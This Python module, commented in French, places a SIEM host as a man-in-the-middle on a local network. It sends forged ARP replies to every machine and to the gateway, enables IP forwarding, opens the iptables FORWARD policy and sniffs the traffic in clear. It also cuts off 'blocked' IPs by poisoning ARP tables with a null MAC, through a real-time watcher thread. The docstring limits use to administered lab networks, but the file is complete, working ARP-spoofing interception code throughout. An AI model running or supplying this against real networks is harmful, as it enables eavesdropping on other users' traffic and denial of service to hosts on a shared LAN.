"""
ARP Spoofing module — positionne le SIEM comme MITM sur le réseau local.

Fonctionnement :
  1. Le SIEM envoie de faux ARP replies à chaque machine : "je suis le gateway"
  2. Le SIEM envoie de faux ARP replies au gateway : "je suis chaque machine"
  3. IP forwarding activé → le SIEM retransmet tout le trafic normalement
  4. La capture Scapy voit le trafic en clair sur wlp1s0

ARP Watcher :
  Thread dédié qui sniffe les paquets ARP en temps réel.
  Pour chaque IP bloquée, il répond INSTANTANÉMENT aux ARP requests
  et contre-empoisonne immédiatement les ARP replies légitimes de l'attaquant.

Usage : réservé aux réseaux dont on est l'administrateur (test/lab).
"""
import threading
import time
import logging
import subprocess
import socket
from scapy.all import ARP, Ether, srp, sendp, sniff, get_if_hwaddr


class ARPSpoofer:
    def __init__(self, interface, gateway_ip):
        self.interface = interface
        self.gateway_ip = gateway_ip
        self.siem_mac = get_if_hwaddr(interface)
        self.stop_event = threading.Event()
        self.thread = None
        self.watcher_thread = None
        self.logger = logging.getLogger(__name__)
        # Cache MAC : ip -> mac
        self._mac_cache = {}
        # IPs bloquées : le watcher les surveille en temps réel
        self._blocked_ips = set()
        self._blocked_ips_lock = threading.Lock()

    def add_blocked_ip(self, ip):
        """Enregistre une IP bloquée et applique le black-hole immédiatement."""
        with self._blocked_ips_lock:
            self._blocked_ips.add(ip)
        threading.Thread(
            target=self._immediate_blackhole,
            args=(ip,),
            daemon=True
        ).start()

    def _immediate_blackhole(self, blocked_ip):
        """Applique le black-hole à toutes les machines connues immédiatement
        (sans attendre le prochain cycle _loop). Appelé dans un thread séparé.
        """
        blocked_mac = self._mac_cache.get(blocked_ip)
        gateway_mac = self._mac_cache.get(self.gateway_ip)
        targets = list(self._mac_cache.items())

        for ip, mac in targets:
            if ip == blocked_ip or ip == self._get_local_ip():
                continue
            self._blackhole(ip, mac, blocked_ip, count=5)

        if gateway_mac:
            self._blackhole(self.gateway_ip, gateway_mac, blocked_ip, count=5)

        if blocked_mac:
            for ip, mac in targets:
                if ip == blocked_ip or ip == self._get_local_ip():
                    continue
                self._blackhole(blocked_ip, blocked_mac, ip, count=5)
            if gateway_mac:
                self._blackhole(blocked_ip, blocked_mac, self.gateway_ip, count=5)

        self.logger.info(f"Black-hole immédiat appliqué pour {blocked_ip} sur {len(targets)} machines.")

    def remove_blocked_ip(self, ip):
        """Retire une IP de la surveillance ARP (après déblocage)."""
        with self._blocked_ips_lock:
            self._blocked_ips.discard(ip)

    def _get_mac(self, ip, retries=3):
        """Résout la MAC d'une IP via ARP request."""
        if ip in self._mac_cache:
            return self._mac_cache[ip]
        for _ in range(retries):
            try:
                ans, _ = srp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                    iface=self.interface, timeout=1, verbose=0
                )
                if ans:
                    mac = ans[0][1].hwsrc
                    self._mac_cache[ip] = mac
                    return mac
            except Exception:
                pass
        return None

    def _get_local_ip(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip

    # MAC morte : aucun équipement ne possède cette adresse → l'AP drop les frames à L2
    DEAD_MAC = "00:00:00:00:00:00"

    def _spoof(self, target_ip, target_mac, spoof_ip, count=3):
        """Envoie un faux ARP reply : dit à target_ip que spoof_ip = notre MAC."""
        pkt = Ether(dst=target_mac) / ARP(
            op=2,
            pdst=target_ip, hwdst=target_mac,
            psrc=spoof_ip, hwsrc=self.siem_mac
        )
        sendp(pkt, iface=self.interface, verbose=0, count=count)

    def _blackhole(self, target_ip, target_mac, blocked_ip, count=5):
        """Empoisonne target_ip en lui disant que blocked_ip = MAC morte.
        Les frames envoyées vers blocked_ip sont droppées à L2 par l'AP/switch,
        indépendamment du routing IP ou d'iptables.
        """
        pkt = Ether(dst=target_mac) / ARP(
            op=2,
            pdst=target_ip, hwdst=target_mac,
            psrc=blocked_ip, hwsrc=self.DEAD_MAC
        )
        sendp(pkt, iface=self.interface, verbose=0, count=count)

    def _restore(self, target_ip, target_mac, real_ip, real_mac):
        """Restaure la vraie entrée ARP d'une machine."""
        pkt = Ether(dst=target_mac) / ARP(
            op=2,
            pdst=target_ip, hwdst=target_mac,
            psrc=real_ip, hwsrc=real_mac
        )
        sendp(pkt, iface=self.interface, count=5, verbose=0)

    def _get_targets(self, network_prefix):
        """Retourne les IPs actives du réseau (via ARP scan).
        Les hôtes déjà connus (dans _mac_cache) sont toujours inclus même s'ils
        ne répondent plus au scan — évite de stopper l'empoisonnement d'un attaquant
        bloqué qui ne répond plus aux ARP requests.
        """
        local_ip = self._get_local_ip()
        seen = {}
        try:
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network_prefix + "0/24"),
                iface=self.interface, timeout=3, verbose=0
            )
            for _, rcv in ans:
                ip = rcv.psrc
                mac = rcv.hwsrc
                if ip != local_ip and ip != self.gateway_ip:
                    seen[ip] = mac
                    self._mac_cache[ip] = mac
        except Exception as e:
            self.logger.error(f"Erreur ARP scan: {e}")

        for ip, mac in self._mac_cache.items():
            if ip != local_ip and ip != self.gateway_ip and ip not in seen:
                seen[ip] = mac

        return list(seen.items())

    def _enable_ip_forward(self):
        """Active le forwarding IP et autorise le trafic en transit (FORWARD ACCEPT)."""
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write("1")
            self.logger.info("IP forwarding activé.")
        except Exception as e:
            self.logger.error(f"Impossible d'activer IP forwarding: {e}")
        try:
            subprocess.run(["iptables", "-P", "FORWARD", "ACCEPT"], check=True)
            self.logger.info("iptables FORWARD policy → ACCEPT.")
        except Exception as e:
            self.logger.warning(f"Impossible de modifier la policy FORWARD: {e}")

    def _disable_ip_forward(self):
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write("0")
        except Exception:
            pass

    def _arp_watcher_loop(self):
        """Sniffe les paquets ARP en temps réel et contre-empoisonne instantanément
        pour les IPs bloquées. Deux cas traités :
          - ARP request "who has blocked_IP?" → répondre immédiatement avec notre MAC
          - ARP reply de blocked_IP → contre-empoisonner le destinataire immédiatement
        """
        def handle_arp(pkt):
            if not pkt.haslayer(ARP):
                return
            arp = pkt[ARP]

            # Ignorer nos propres paquets ARP pour éviter la boucle de rétroaction
            if arp.hwsrc == self.siem_mac:
                return

            with self._blocked_ips_lock:
                blocked = set(self._blocked_ips)

            # Cas 1 : quelqu'un demande "who has blocked_IP?" → répondre avec MAC morte
            if arp.op == 1 and arp.pdst in blocked:
                requester_mac = arp.hwsrc
                requester_ip = arp.psrc
                if requester_mac and requester_ip:
                    self._blackhole(requester_ip, requester_mac, arp.pdst, count=5)

            # Cas 2 : blocked_IP envoie un vrai ARP reply → black-hole le destinataire
            elif arp.op == 2 and arp.psrc in blocked:
                recipient_ip = arp.pdst
                recipient_mac = arp.hwdst
                if recipient_ip and recipient_mac and recipient_mac != "ff:ff:ff:ff:ff:ff":
                    self._blackhole(recipient_ip, recipient_mac, arp.psrc, count=5)

            # Cas 3 : blocked_IP envoie un ARP request → lui répondre avec MAC morte pour sa cible
            elif arp.op == 1 and arp.psrc in blocked:
                self._blackhole(arp.psrc, arp.hwsrc, arp.pdst, count=5)

        try:
            sniff(
                iface=self.interface,
                filter="arp",
                prn=handle_arp,
                store=0,
                stop_filter=lambda x: self.stop_event.is_set()
            )
        except Exception as e:
            self.logger.error(f"ARP watcher erreur: {e}")

    def _loop(self):
        gateway_mac = self._get_mac(self.gateway_ip)
        if not gateway_mac:
            self.logger.error(f"Impossible de résoudre la MAC du gateway {self.gateway_ip} — ARP spoofing annulé.")
            return

        local_ip = self._get_local_ip()
        network_prefix = ".".join(local_ip.split(".")[:3]) + "."

        self.logger.info(f"ARP spoofing actif — gateway: {self.gateway_ip} ({gateway_mac})")
        self.logger.info("Scan initial des cibles...")

        targets = self._get_targets(network_prefix)
        self.logger.info(f"{len(targets)} machines trouvées à intercepter.")

        last_refresh = time.time()

        while not self.stop_event.is_set():
            if time.time() - last_refresh > 60:
                targets = self._get_targets(network_prefix)
                last_refresh = time.time()

            with self._blocked_ips_lock:
                blocked = set(self._blocked_ips)

            for i, (target_ip, target_mac) in enumerate(targets):
                if target_ip in blocked:
                    # IP bloquée : black-hole chez toutes les autres machines
                    # → personne ne peut lui envoyer de frames (drop L2 par l'AP)
                    for j, (other_ip, other_mac) in enumerate(targets):
                        if i != j:
                            self._blackhole(other_ip, other_mac, target_ip)
                    self._blackhole(self.gateway_ip, gateway_mac, target_ip)
                    # Aussi black-hole le monde entier chez l'attaquant
                    # → l'attaquant ne peut envoyer à personne
                    for j, (other_ip, other_mac) in enumerate(targets):
                        if i != j:
                            self._blackhole(target_ip, target_mac, other_ip)
                    self._blackhole(target_ip, target_mac, self.gateway_ip)
                    continue

                # Machine normale : MITM classique
                self._spoof(target_ip, target_mac, self.gateway_ip)
                self._spoof(self.gateway_ip, gateway_mac, target_ip)

                for j, (other_ip, other_mac) in enumerate(targets):
                    if i == j:
                        continue
                    if other_ip not in blocked:
                        self._spoof(target_ip, target_mac, other_ip)

            time.sleep(0.5)

        self.logger.info("Restauration des tables ARP...")
        for target_ip, target_mac in targets:
            self._restore(target_ip, target_mac, self.gateway_ip, gateway_mac)
            self._restore(self.gateway_ip, gateway_mac, target_ip, target_mac)
            for other_ip, other_mac in targets:
                if other_ip != target_ip:
                    self._restore(target_ip, target_mac, other_ip, other_mac)

    def start(self):
        self._enable_ip_forward()
        self.stop_event.clear()
        self.thread = threading.Thread(target=self._loop, daemon=True, name="ARPSpoofer")
        self.thread.start()
        self.watcher_thread = threading.Thread(target=self._arp_watcher_loop, daemon=True, name="ARPWatcher")
        self.watcher_thread.start()
        self.logger.info("ARP Watcher démarré — surveillance temps réel des IPs bloquées.")

    def stop(self):
        self.stop_event.set()
        if self.thread:
            self.thread.join(timeout=10)
        if self.watcher_thread:
            self.watcher_thread.join(timeout=5)
        self._disable_ip_forward()
        self.logger.info("ARP spoofing arrêté, tables ARP restaurées.")
